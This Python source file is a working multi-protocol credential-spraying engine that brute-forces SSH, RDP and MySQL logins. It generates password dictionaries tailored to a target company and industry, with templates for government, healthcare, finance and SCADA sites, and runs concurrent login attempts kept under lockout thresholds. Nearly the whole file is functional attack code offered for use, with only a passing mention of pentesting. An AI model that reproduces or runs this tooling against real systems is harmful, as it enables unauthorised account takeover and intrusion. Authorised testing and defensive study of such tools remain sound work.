"""
Multi-protocol credential spraying / password-bruteforce engine.

Supported protocols
-------------------
- **SSH**     via ``asyncssh``  (async, native)
- **RDP**     via ``xfreerdp`` subprocess  (auth-only flag)
- **MySQL**   via ``aiomysql``  (async, native)

Concurrency is gated by ``asyncio.Semaphore`` so the attacker never opens
more than *max_concurrency* simultaneous connections — this avoids tripping
rate-limit / account-lockout defences on the target side.

A built-in social-engineering dictionary generator produces candidate
passwords from company names, usernames, seasons, years, and common
keyboard-walk patterns.
"""

import asyncio
import itertools
import platform
import re
import subprocess
from datetime import datetime, timezone
from enum import Enum
from typing import Any, ClassVar, Dict, List, Optional

from loguru import logger
from pydantic import BaseModel, Field


# ═══════════════════════════════════════════════════════════════════════════════
# Protocol enumeration
# ═══════════════════════════════════════════════════════════════════════════════

class Protocol(str, Enum):
    SSH = "ssh"
    RDP = "rdp"
    MYSQL = "mysql"


# ═══════════════════════════════════════════════════════════════════════════════
# SprayResult
# ═══════════════════════════════════════════════════════════════════════════════

class SprayResult(BaseModel):
    """Single credential-guessing attempt result."""

    protocol: str
    target: str
    port: int
    username: str
    password: str
    success: bool = False
    error: Optional[str] = None
    duration_ms: float = 0.0
    timestamp: datetime = Field(default_factory=lambda: datetime.now(timezone.utc))


class SpraySummary(BaseModel):
    """Aggregate result of a spraying campaign."""

    protocol: str
    total_attempts: int = 0
    successful: int = 0
    failed: int = 0
    errors: int = 0
    credentials: List[SprayResult] = Field(default_factory=list)
    duration_sec: float = 0.0


# ═══════════════════════════════════════════════════════════════════════════════
# Password dictionary generator
# ═══════════════════════════════════════════════════════════════════════════════

class PasswordDictGenerator:
    """
    Build a social-engineering password dictionary from target metadata.

    Usage::

        passwords = PasswordDictGenerator.generate(
            company="acme", usernames=["admin", "root"],
            keywords=["corp", "portal"], year=2026,
        )
    """

    # Top-500+ weak passwords (sourced from RockYou, SecLists, breach corpora)
    COMMON_PASSWORDS: ClassVar[List[str]] = [
        # Top 50 — highest hit-rate in real engagements
        "admin", "password", "123456", "12345678", "qwerty", "abc123",
        "monkey", "1234567", "letmein", "trustno1", "dragon", "baseball",
        "iloveyou", "master", "sunshine", "welcome", "shadow", "ashley",
        "football", "jesus", "michael", "ninja", "mustang", "password1",
        "root", "toor", "administrator", "guest", "test", "user",
        "passwd", "Passw0rd", "P@ssw0rd", "Admin123", "Root123",
        "changeme", "secret", "qwerty123", "123123", "1234567890",
        "1q2w3e4r", "qazwsx", "!@#$%^&*", "zaq12wsx", "qwe123",
        "temp123", "temp", "backup", "server", "cisco",
        # Extended top 200
        "123456789", "12345678", "12345", "111111", "1234567",
        "1234567890", "0", "000000", "qwertyuiop",
        "1qaz2wsx", "password123", "qwerty1", "qwerty12345",
        "admin123", "admin1", "administrator123",
        "welcome1", "welcome123", "letmein1", "letmein123",
        "passw0rd", "pass123", "Passw0rd!", "P@ssword", "P@55w0rd",
        "abc123456", "123abc", "11111111", "121212", "123123123",
        "123321", "666666", "7777777", "888888", "88888888",
        "987654321", "987654", "qweasdzxc", "qwe123456",
        "1q2w3e4r5t", "1q2w3e4r5t6y", "qwerty123456",
        "asd123", "asdf1234", "asdfgh123", "zxcvbn123",
        "hello", "hello123", "hello1", "charlie", "charlie123",
        "computer", "internet", "password.", "password!",
        "batman", "superman", "spiderman",
        "starwars", "harrypotter", "twilight",
        "hunter", "hunter1", "hunter2", "killer", "killer123",
        "fuckyou", "fuckyou1", "biteme", "asshole", "asshole1",
        "princess", "princess1", "angel", "angel1", "babygirl",
        "lovely", "lovely1", "iloveyou1", "iloveyou2",
        "freedom", "freedom1", "america", "england",
        "thomas", "andrew", "joshua", "charlie", "william",
        "george", "daniel", "jessica", "jennifer", "amanda",
        "nicole", "chelsea", "elizabeth", "matthew",
        "soccer", "baseball1", "football1", "hockey",
        "lakers", "yankees", "cowboys", "steelers",
        "access", "access123", "oracle", "oracle123",
        "demo", "demo123", "demo1", "training", "training123",
        "dev", "dev123", "dev1", "devops", "devops123",
        "stage", "staging", "prod", "production",
        "sysadmin", "sysadmin123", "operator", "operator123",
        "cisco123", "juniper", "juniper123", "netgear",
        "linksys", "dlink", "tplink",
        # Chinese common passwords
        "admin888", "admin666", "admin@123", "admin@888",
        "Admin@123", "Admin@888", "Admin#123",
        "woaini", "woaini1314", "woaini520",
        "5201314", "1314520", "520520", "1314521",
        "a123456", "a123456789", "abc123456789",
        "qq123456", "QQ123456",
        "taobao", "taobao123", "weixin", "weixin123",
        "alipay", "alipay123", "baidu", "baidu123",
        "China123", "China@123", "china123",
        "Passw0rd!", "Password@123", "test@123", "Test@123",
        "Ceshi123", "ceshi123", "ceshi@123",
        "wang123", "zhang123", "li123", "zhao123",
        "wang123456", "adminwang", "adminli", "adminzhang",
        "shanghai", "beijing", "shenzhen", "guangzhou",
        "123456@qq", "123456@163", "123456789@qq",
        "woaibeijing", "woaizhongguo",
        "ilovechina", "我爱中国", "admin我爱",
        "mimade", "mima123", "mima123456",
        "yonghu", "yonghu123", "superuser", "superuser123",
        "guanliyuan", "guanli", "guanli123",
        "xitong", "xitong123", "anquan", "anquan123",
        "shujuku", "shujuku123", "fuwuqi", "fuwuqi123",
        "sheji", "sheji123", "gongchengshi",
        "zabbix", "zabbix123", "nagios", "nagios123",
        "elastic", "elastic123", "kibana", "kibana123",
        "hadoop", "hadoop123", "spark", "spark123",
        "docker", "docker123", "kubernetes", "k8s123",
        "gitlab", "gitlab123", "jenkins123",
        "mysql", "mysql123", "postgres", "postgres123",
        "mongodb", "mongodb123", "redis", "redis123",
        "nginx", "nginx123", "apache", "apache123",
        "tomcat", "tomcat123", "weblogic", "weblogic123",
        "websphere", "jboss", "jboss123", "wildfly",
        # Protocol-specific factory defaults
        "calvin", "secret", "SNMP", "private",
        "default", "system", "security",
        "cisco", "router", "switch",
        "enable", "telnet", "console",
        "setup", "initial", "factory",
        "sa", "sys", "system", "manager", "dba",
        "netscreen", "fortinet", "fortigate",
        "polycom", "avaya", "vodafone", "samsung",
        "vmware", "vmware123", "xen", "hyperv",
        "nutanix", "nutanix/4u", "Prisma123",
        "solarwinds123", "symantec", "mcafee",
        "splunk", "splunk123",
        "dell", "dell123", "hp123", "ibm123",
        "lenovo", "lenovo123", "asus", "asus123",
        "raspberry", "pi", "raspberrypi",
        "alpine", "ubuntu", "debian", "centos", "fedora",
        "redhat", "suse", "kali",
        "securosis", "paloalto", "checkpoint",
        "fireeye", "crowdstrike", "carbonblack",
        "sentinel", "defender", "antivirus",
        "backuppc", "backuppc123", "veeam", "veeam123",
        "webmaster", "webadmin", "siteadmin",
        "postmaster", "hostmaster", "noreply",
        "info", "support", "sales", "office",
        "monitor", "monitor123", "sensor", "sensor123",
        "upload", "upload123", "ftp", "ftp123",
        "anonymous", "ftpuser", "ftptest",
        "scanner", "scanner123", "agent", "agent123",
        "adm", "adm123", "adm1", "rooter", "root123",
        "rootadmin", "tooradmin", "r00t", "r00t123",
        "4dm1n", "4dm1n123", "@dm1n", "@dm1n123",
        "adm1n", "adm1n123", "r0ot", "r0ot123",
    ]

    INDUSTRY_TEMPLATES: ClassVar[Dict[str, List[str]]] = {
        "finance": [
            "Finance", "Bank", "Trading", "SWIFT", "Bloomberg", "Reuters",
            "Fintech", "Payment", "Wire", "ACH", "SEPA", "FIXProtocol",
            "Nasdaq", "NYSE", "LSE", "HKEX", "SSE", "SZSE",
            "Futures", "Options", "Derivatives", "FX", "Forex",
            "Custody", "Clearing", "Settlement", "Ledger",
            "Compliance", "KYC", "AML", "FATCA", "MiFID",
            "Aladdin", "SimCorp", "Calypso", "Murex", "Summit",
            "Kondor", "WallStreet", "BloombergTerminal",
            "fin", "bank", "trading", "swift", "pay", "wire",
        ],
        "healthcare": [
            "Med", "Health", "Patient", "HIPAA", "EMR", "EHR",
            "Pharma", "Clinic", "Hospital", "Doctor", "Nurse",
            "Medical", "Surgery", "Radiology", "Pathology",
            "Oncology", "Cardiology", "Neurology", "Pediatrics",
            "Pharmacy", "Prescription", "Dispense", "Drug",
            "Epic", "EpicCare", "Cerner", "Meditech", "AllScripts",
            "PACS", "DICOM", "HL7", "FHIR", "RIS",
            "med", "health", "patient", "rx", "drug",
        ],
        "gov": [
            "Gov", "State", "Federal", "Classified", "TopSecret",
            "Confidential", "SecretClear", "SCI", "NOFORN",
            "Intelligence", "Defense", "Military", "Army", "Navy",
            "AirForce", "Marines", "CoastGuard", "NationalGuard",
            "Homeland", "FEMA", "CIA", "FBI", "NSA", "DHS",
            "Diplomat", "Embassy", "Consulate", "Passport",
            "Election", "Vote", "Ballot", "Citizen",
            "gov", "state", "federal", "classified",
        ],
        "manufacturing": [
            "Factory", "SCADA", "PLC", "OT", "MES", "CNC",
            "Robot", "Automation", "Conveyor", "Assembly",
            "Production", "Manufacturing", "Industrial",
            "Siemens", "Rockwell", "AB", "AllenBradley",
            "Mitsubishi", "Omron", "Schneider", "FANUC",
            "Modbus", "Profinet", "EtherNetIP", "OPCUA",
            "Line1", "Line2", "Line3", "Cell1", "Cell2",
            "factory", "plant", "line", "cell", "station",
        ],
    }

    PROTOCOL_DEFAULTS: ClassVar[Dict[str, List[str]]] = {
        "ssh": [
            "root", "admin", "ubuntu", "centos", "debian", "ec2-user",
            "fedora", "rocky", "almalinux", "opensuse", "arch",
            "pi", "orangepi", "bananapi", "nanopi",
            "git", "jenkins", "deploy", "www", "www-data",
            "postgres", "mysql", "oracle", "redis", "mongodb",
            "docker", "lxc", "incus", "podman",
            "vagrant", "packer", "terraform", "ansible",
            "ftpuser", "ftptest", "anonymous",
            "backup", "restore", "sync",
            "monitor", "nagios", "zabbix", "splunk",
            "dev", "dev1", "devops", "cicd", "pipeline",
            "test", "tester", "tester1", "qa", "staging",
        ],
        "rdp": [
            "Administrator", "admin", "user", "guest",
            "Admin", "User", "RDPUser", "RDUser",
            "RemoteUser", "RemoteAdmin", "TerminalServer",
        ],
        "mysql": [
            "root", "admin", "mysql", "test", "user",
            "dbadmin", "dba", "database", "web", "app",
            "backup", "repl", "replication", "readonly",
        ],
    }

    SEASONS: ClassVar[List[str]] = [
        "Spring", "Summer", "Autumn", "Winter",
        "spring", "summer", "autumn", "winter",
    ]

    MONTHS: ClassVar[List[str]] = [
        "January", "February", "March", "April", "May", "June",
        "July", "August", "September", "October", "November", "December",
        "jan", "feb", "mar", "apr", "may", "jun",
        "jul", "aug", "sep", "oct", "nov", "dec",
    ]

    @staticmethod
    def generate(
        company: str = "",
        usernames: List[str] | None = None,
        keywords: List[str] | None = None,
        year: int | None = None,
        include_common: bool = True,
    ) -> List[str]:
        """
        Produce a deduplicated, ranked password list.

        Parameters
        ----------
        company : str
            Target organisation name (lowercase).
        usernames : list
            Known or guessed usernames.
        keywords : list
            Additional context words (product names, locations, …).
        year : int
            Current / founding year for year-suffix patterns.
        include_common : bool
            Prepend the top-50 weak-password list.
        """
        usernames = usernames or []
        keywords = keywords or []
        year = year or datetime.now().year

        candidates: List[str] = []

        # 1. Common passwords first (highest hit-rate in real engagements)
        if include_common:
            candidates.extend(PasswordDictGenerator.COMMON_PASSWORDS)

        # 2. Username-based
        for u in usernames:
            u_lower = u.lower()
            candidates.extend([
                u, u_lower, u_lower[::-1],            # username, lower, reversed
                f"{u_lower}123", f"{u_lower}123!",     # username123
                f"{u_lower}@{year}",                    # username@2026
                f"{u_lower}#{year % 100:02d}",           # username#26
            ])

        # 3. Company / keyword mutations
        base_words = [company] + keywords if company else keywords
        for word in base_words:
            if not word:
                continue
            w = word.lower()
            candidates.extend([
                w, w.capitalize(), w.upper(),
                f"{w}{year}", f"{w}{year % 100:02d}",       # acme2026, acme26
                f"{w}@{year}", f"{w}#{year % 100:02d}",
                f"{w}123", f"{w}123!", f"{w}1234",
                f"{w}@123", f"{w}#123",
                f"{w}!", f"{w}@", f"{w}#",
                f"{w.capitalize()}{year}",                   # Acme2026
                f"{w.capitalize()}@{year}",
            ])
            # Leet-speak variants
            candidates.extend(PasswordDictGenerator._leet_variants(w))

        # 4. Seasonal / temporal patterns
        for season in PasswordDictGenerator.SEASONS:
            candidates.extend([
                season, f"{season}{year}", f"{season}{year % 100:02d}",
                f"{season}!", f"{season}@{year}",
            ])

        for month in PasswordDictGenerator.MONTHS:
            candidates.append(f"{month}{year}")
            candidates.append(f"{month}{year % 100:02d}")

        # 5. Keyboard walks
        candidates.extend(PasswordDictGenerator._keyboard_walks())

        # 6. Number sequences
        for n in range(0, 100):
            candidates.append(str(n).zfill(2))
        for n in range(1900, year + 1):
            candidates.append(str(n))

        # Deduplicate while preserving order
        seen: set = set()
        unique: List[str] = []
        for p in candidates:
            if p and p not in seen:
                seen.add(p)
                unique.append(p)

        logger.debug(
            f"[password-dict] generated {len(unique)} candidates "
            f"(company={company!r}, users={len(usernames)}, keywords={len(keywords)})"
        )
        return unique

    @staticmethod
    def _leet_variants(word: str) -> List[str]:
        """Generate common leet-speak substitutions."""
        table = str.maketrans({
            'a': '4', 'A': '4',
            'e': '3', 'E': '3',
            'i': '1', 'I': '1',
            'o': '0', 'O': '0',
            's': '5', 'S': '5',
            't': '7', 'T': '7',
            'l': '1', 'L': '1',
        })
        leet = word.translate(table)
        if leet != word:
            return [leet, f"{leet}!", f"{leet}123", f"@{leet}"]
        return []

    @staticmethod
    def _keyboard_walks() -> List[str]:
        """Return common QWERTY keyboard-walk patterns."""
        return [
            "qwerty", "qwerty123", "qwertyuiop",
            "asdfgh", "asdfghjkl",
            "zxcvbnm", "zxcvbnm123",
            "1qaz2wsx", "1q2w3e4r", "1q2w3e4r5t",
            "qazwsx", "qazwsxedc",
            "zaq12wsx", "xsw23edc",
            "!qaz@wsx", "!qaz2wsx",
            "qweasdzxc", "zxcvasdf",
        ]

    @staticmethod
    def generate_contextual(
        protocol: str = "",
        industry: str = "",
        company: str = "",
        usernames: List[str] | None = None,
        keywords: List[str] | None = None,
        year: int | None = None,
        include_common: bool = True,
    ) -> List[str]:
        """Generate a dictionary enriched with protocol + industry context.

        Merges the base generator with protocol-specific usernames/passwords
        and industry keyword templates.
        """
        usernames = list(usernames or [])
        keywords = list(keywords or [])

        # Merge protocol defaults
        proto_defaults = PasswordDictGenerator.PROTOCOL_DEFAULTS.get(protocol.lower(), [])
        usernames.extend(proto_defaults)

        # Merge industry keywords
        industry_templates = PasswordDictGenerator.INDUSTRY_TEMPLATES.get(industry.lower(), [])
        keywords.extend(industry_templates)

        return PasswordDictGenerator.generate(
            company=company,
            usernames=usernames,
            keywords=keywords,
            year=year,
            include_common=include_common,
        )

# ═══════════════════════════════════════════════════════════════════════════════
# Protocol sprayers
# ═══════════════════════════════════════════════════════════════════════════════

class _SSHSprayer:
    """Async SSH credential tester via ``asyncssh``."""

    @staticmethod
    async def try_login(
        host: str,
        port: int,
        username: str,
        password: str,
        timeout: int = 10,
    ) -> SprayResult:
        t0 = asyncio.get_event_loop().time()
        try:
            import asyncssh
        except ImportError:
            return SprayResult(
                protocol="ssh", target=host, port=port,
                username=username, password=password,
                error="asyncssh not installed — pip install asyncssh",
            )

        try:
            conn = await asyncio.wait_for(
                asyncssh.connect(
                    host, port=port,
                    username=username, password=password,
                    known_hosts=None,  # pentest: ignore host keys
                    connect_timeout=timeout,
                    login_timeout=timeout,
                ),
                timeout=timeout + 2,
            )
            conn.close()
            await asyncio.sleep(0.1)
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="ssh", target=host, port=port,
                username=username, password=password,
                success=True, duration_ms=duration,
            )

        except asyncssh.PermissionDenied:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="ssh", target=host, port=port,
                username=username, password=password,
                success=False, error="Permission denied", duration_ms=duration,
            )
        except asyncio.TimeoutError:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="ssh", target=host, port=port,
                username=username, password=password,
                error=f"Timeout ({timeout}s)", duration_ms=duration,
            )
        except Exception as exc:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="ssh", target=host, port=port,
                username=username, password=password,
                error=f"{type(exc).__name__}: {exc}", duration_ms=duration,
            )


class _RDPSprayer:
    """RDP credential tester via ``xfreerdp`` subprocess (auth-only mode)."""

    @staticmethod
    async def try_login(
        host: str,
        port: int,
        username: str,
        password: str,
        timeout: int = 15,
    ) -> SprayResult:
        t0 = asyncio.get_event_loop().time()

        # Escape special characters for FreeRDP command line
        safe_user = username.replace("\\", "\\\\").replace('"', '\\"')
        safe_pass = password.replace("\\", "\\\\").replace('"', '\\"')

        cmd = [
            "xfreerdp",
            f"/v:{host}:{port}",
            f"/u:{safe_user}",
            f"/p:{safe_pass}",
            "/cert-ignore",
            "+auth-only",
            "/sec:nla",
            "/timeout:10000",
        ]

        try:
            try:
                proc = await asyncio.create_subprocess_exec(
                    *cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
                stdout, stderr = await asyncio.wait_for(
                    proc.communicate(), timeout=timeout + 5,
                )
            except NotImplementedError:
                loop = asyncio.get_running_loop()
                proc = await loop.run_in_executor(
                    None,
                    lambda: subprocess.run(cmd, capture_output=True, timeout=timeout + 5),
                )
                stdout, stderr = proc.stdout, proc.stderr
        except FileNotFoundError:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="rdp", target=host, port=port,
                username=username, password=password,
                error="xfreerdp not found — install freerdp2-x11 or freerdp3",
                duration_ms=duration,
            )
        except asyncio.TimeoutError:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="rdp", target=host, port=port,
                username=username, password=password,
                error=f"RDP timeout ({timeout}s)", duration_ms=duration,
            )
        except subprocess.TimeoutExpired:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="rdp", target=host, port=port,
                username=username, password=password,
                error=f"RDP timeout ({timeout}s)", duration_ms=duration,
            )

        duration = (asyncio.get_event_loop().time() - t0) * 1000
        combined = (stdout.decode(errors="replace") + stderr.decode(errors="replace")).lower()

        # FreeRDP success / failure indicators
        success_markers = [
            "authentication success", "connected to", "channel rdpdr",
        ]
        failure_markers = [
            "authentication failure", "bad credentials",
            "logon failure", "account locked",
            "password is incorrect", "access denied",
            "connection failure", "protocol security negotiation failure",
            "errinfo", "negotiation failed",
        ]

        for marker in success_markers:
            if marker in combined:
                return SprayResult(
                    protocol="rdp", target=host, port=port,
                    username=username, password=password,
                    success=True, duration_ms=duration,
                )

        for marker in failure_markers:
            if marker in combined:
                return SprayResult(
                    protocol="rdp", target=host, port=port,
                    username=username, password=password,
                    success=False, error=marker, duration_ms=duration,
                )

        return SprayResult(
            protocol="rdp", target=host, port=port,
            username=username, password=password,
            success=False, error=f"RDP exit={proc.returncode}: {combined[:200]}",
            duration_ms=duration,
        )


class _MySQLSprayer:
    """Async MySQL credential tester via ``aiomysql``."""

    @staticmethod
    async def try_login(
        host: str,
        port: int,
        username: str,
        password: str,
        timeout: int = 10,
    ) -> SprayResult:
        t0 = asyncio.get_event_loop().time()
        try:
            import aiomysql
        except ImportError:
            return SprayResult(
                protocol="mysql", target=host, port=port,
                username=username, password=password,
                error="aiomysql not installed — pip install aiomysql",
            )

        try:
            conn = await asyncio.wait_for(
                aiomysql.connect(
                    host=host, port=port,
                    user=username, password=password,
                    connect_timeout=timeout,
                ),
                timeout=timeout + 2,
            )
            conn.close()
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="mysql", target=host, port=port,
                username=username, password=password,
                success=True, duration_ms=duration,
            )

        except asyncio.TimeoutError:
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="mysql", target=host, port=port,
                username=username, password=password,
                error=f"Timeout ({timeout}s)", duration_ms=duration,
            )
        except Exception as exc:
            msg = f"{type(exc).__name__}: {exc}"
            success = False
            # MySQL error 1045 = Access denied (valid user, wrong pass)
            error_code = getattr(exc, "args", [None])[0] if hasattr(exc, "args") else None
            if str(error_code) == "1045":
                msg = "Access denied (1045)"
            duration = (asyncio.get_event_loop().time() - t0) * 1000
            return SprayResult(
                protocol="mysql", target=host, port=port,
                username=username, password=password,
                success=success, error=msg, duration_ms=duration,
            )


# ═══════════════════════════════════════════════════════════════════════════════
# Spray engine
# ═══════════════════════════════════════════════════════════════════════════════

DEFAULT_PORTS: Dict[Protocol, int] = {
    Protocol.SSH: 22,
    Protocol.RDP: 3389,
    Protocol.MYSQL: 3306,
}

_SPRAYERS = {
    Protocol.SSH: _SSHSprayer,
    Protocol.RDP: _RDPSprayer,
    Protocol.MYSQL: _MySQLSprayer,
}


class CredentialSprayEngine:
    """
    Orchestrate multi-target, multi-user, multi-password credential spraying.

    Concurrency is controlled by an internal ``asyncio.Semaphore``.

    Usage::

        engine = CredentialSprayEngine(max_concurrency=3)
        summary = await engine.spray(
            targets=["10.0.0.5"],
            protocol=Protocol.SSH,
            usernames=["root", "admin"],
            passwords=PasswordDictGenerator.generate(company="acme"),
        )
        for cred in summary.credentials:
            print(f"[+] {cred.username}:{cred.password} @ {cred.target}:{cred.port}")
    """

    def __init__(self, max_concurrency: int = 3) -> None:
        if max_concurrency < 1:
            raise ValueError("max_concurrency must be >= 1")
        if max_concurrency > 20:
            logger.warning(
                f"max_concurrency={max_concurrency} is high — "
                "this may trigger target-side lockout / rate-limiting"
            )
        self.max_concurrency = max_concurrency
        self._semaphore = asyncio.Semaphore(max_concurrency)

    # ── public API ─────────────────────────────────────────────────────

    async def spray(
        self,
        targets: List[str],
        protocol: Protocol,
        usernames: List[str],
        passwords: List[str],
        *,
        port: int | None = None,
        timeout: int = 10,
        stop_on_first: bool = False,
    ) -> SpraySummary:
        """
        Spray credentials across targets × usernames × passwords.

        Parameters
        ----------
        targets : list[str]
            IP addresses or hostnames.
        protocol : Protocol
            One of ``ssh``, ``rdp``, ``mysql``.
        usernames : list[str]
            Username list (ordered — most likely first).
        passwords : list[str]
            Password list (ordered — most likely first).
        port : int or None
            Override the default port for *protocol*.
        timeout : int
            Per-attempt timeout in seconds.
        stop_on_first : bool
            If True, stop the campaign as soon as any password works for a
            given (target, username) pair.
        """
        if port is None:
            port = DEFAULT_PORTS[protocol]

        sprayer = _SPRAYERS.get(protocol)
        if sprayer is None:
            return SpraySummary(
                protocol=protocol.value,
                errors=1,
            )

        summary = SpraySummary(protocol=protocol.value)
        t0 = asyncio.get_event_loop().time()

        # Build task list: (target, username, password)
        tasks: List[asyncio.Task] = []
        task_metadata: Dict[int, tuple] = {}  # id(task) → (target, username, password)

        for target in targets:
            for username in usernames:
                for password in passwords:
                    task = asyncio.create_task(
                        self._spray_one(
                            sprayer, target, port, username, password, timeout,
                        )
                    )
                    tasks.append(task)
                    task_metadata[id(task)] = (target, username, password)

        # Wait for all tasks
        results = await asyncio.gather(*tasks, return_exceptions=True)

        found_creds: Dict[tuple, bool] = {}  # (target, username) → found?

        for i, result in enumerate(results):
            if isinstance(result, Exception):
                summary.errors += 1
                logger.warning(f"[spray] task error: {result}")
                continue

            sprayed: SprayResult = result
            summary.total_attempts += 1

            if sprayed.success:
                summary.successful += 1
                summary.credentials.append(sprayed)
                key = (sprayed.target, sprayed.username)
                found_creds[key] = True
                logger.success(
                    f"[spray] {sprayed.username}:{sprayed.password} @ "
                    f"{sprayed.target}:{sprayed.port} ({sprayed.protocol})"
                )
            elif sprayed.error:
                summary.errors += 1
            else:
                summary.failed += 1

            if stop_on_first:
                key = (sprayed.target, sprayed.username)
                if found_creds.get(key):
                    # Cancel remaining tasks for this (target, username)
                    for j, t in enumerate(tasks):
                        if j > i and not t.done():
                            tm = task_metadata.get(id(t))
                            if tm and tm[0] == sprayed.target and tm[1] == sprayed.username:
                                t.cancel()

        summary.duration_sec = asyncio.get_event_loop().time() - t0

        logger.info(
            f"[spray] finished: {summary.total_attempts} attempts, "
            f"{summary.successful} success, {summary.failed} failed, "
            f"{summary.errors} errors in {summary.duration_sec:.1f}s"
        )
        return summary

    # ── internal ───────────────────────────────────────────────────────

    async def _spray_one(
        self,
        sprayer: Any,
        target: str,
        port: int,
        username: str,
        password: str,
        timeout: int,
    ) -> SprayResult:
        """Single credential attempt, guarded by the semaphore."""
        async with self._semaphore:
            return await sprayer.try_login(target, port, username, password, timeout)

    # ── convenience: spray with dictionary ────────────────────────────

    async def spray_with_dict(
        self,
        targets: List[str],
        protocol: Protocol,
        usernames: List[str],
        *,
        company: str = "",
        keywords: List[str] | None = None,
        year: int | None = None,
        port: int | None = None,
        timeout: int = 10,
        stop_on_first: bool = False,
    ) -> SpraySummary:
        """
        Shorthand: generate a social-engineering dictionary and spray.

        Combines ``PasswordDictGenerator.generate`` + ``self.spray``.
        """
        passwords = PasswordDictGenerator.generate(
            company=company, usernames=usernames,
            keywords=keywords, year=year,
            include_common=True,
        )
        return await self.spray(
            targets=targets, protocol=protocol,
            usernames=usernames, passwords=passwords,
            port=port, timeout=timeout, stop_on_first=stop_on_first,
        )
